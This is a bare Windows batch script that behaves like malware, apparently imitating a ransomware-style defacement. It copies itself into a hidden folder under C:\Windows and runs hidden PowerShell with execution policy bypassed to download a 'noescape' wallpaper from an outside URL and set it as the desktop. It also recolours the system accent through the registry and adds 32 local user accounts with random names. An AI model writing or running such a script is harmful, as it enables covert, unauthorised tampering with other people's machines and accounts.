@echo off
setlocal EnableDelayedExpansion

set "TMPDIR=C:\Windows\tmp64"
if not exist "%TMPDIR%" mkdir "%TMPDIR%" >nul 2>&1
attrib +h "%TMPDIR%" >nul 2>&1

set "SELF=%~f0"
set "DEST=%TMPDIR%\%~nx0"
if /i not "%SELF%"=="%DEST%" (
    copy /y "%SELF%" "%DEST%" >nul 2>&1
    attrib +h "%DEST%" >nul 2>&1
)

set "WP=%TMPDIR%\wallpaper.jpg"
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Invoke-WebRequest -UseBasicParsing -Uri 'https://documents.trendmicro.com/images/TEx/noescapewallpaper1Q1BFl2E.jpg' -OutFile '%WP%'" >nul 2>&1

powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Add-Type -TypeDefinition 'using System.Runtime.InteropServices; public class W { [DllImport(\"user32.dll\", CharSet=CharSet.Auto)] public static extern int SystemParametersInfo(int u, int p, string s, int f); }'; [W]::SystemParametersInfo(20, 0, '%WP%', 3)" >nul 2>&1

reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Themes\Personalize" /v AccentColor /t REG_DWORD /d 0x000000FF /f >nul 2>&1
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Themes\Personalize" /v ColorPrevalence /t REG_DWORD /d 1 /f >nul 2>&1

set "CHARS=0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
for /L %%i in (1,1,32) do (
    set "NAME="
    set /a "LEN=!random! %% 5 + 8"
    for /L %%j in (1,1,!LEN!) do (
        set /a "IDX=!random! %% 62"
        call set "C=%%CHARS:~!IDX!,1%%"
        set "NAME=!NAME!!C!"
    )
    net user "!NAME!" /add >nul 2>&1
)

endlocal
